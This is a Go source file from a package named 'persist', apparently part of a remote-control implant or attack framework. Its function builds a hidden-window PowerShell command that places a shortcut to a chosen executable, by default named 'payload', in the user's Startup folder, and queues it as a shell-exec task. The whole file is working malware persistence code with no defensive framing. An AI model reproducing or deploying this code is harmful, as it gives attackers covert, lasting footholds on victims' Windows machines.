package persist

import (
	"fmt"
	"strings"
)

// StartupShortcut builds a PowerShell command that creates a .lnk in the
// current user's Startup folder. It returns the shortcut file name and the
// command to queue as a shell-exec task.
func StartupShortcut(exePath string) (name string, command string) {
	exePath = strings.TrimSpace(exePath)

	name = exePath
	if idx := strings.LastIndex(name, `\`); idx >= 0 {
		name = name[idx+1:]
	}
	if idx := strings.LastIndex(name, "."); idx > 0 {
		name = name[:idx]
	}
	if name == "" {
		name = "payload"
	}
	name += ".lnk"

	ps := fmt.Sprintf(
		"$l=[Environment]::GetFolderPath('Startup')+'\\%s';$s=(New-Object -ComObject WScript.Shell).CreateShortcut($l);$s.TargetPath='%s';$s.Save()",
		psQuote(name), psQuote(exePath),
	)
	command = "powershell -NoProfile -WindowStyle Hidden -Command \"" + ps + "\""
	return name, command
}

// psQuote escapes a value for a single-quoted PowerShell string.
func psQuote(s string) string {
	return strings.ReplaceAll(s, "'", "''")
}
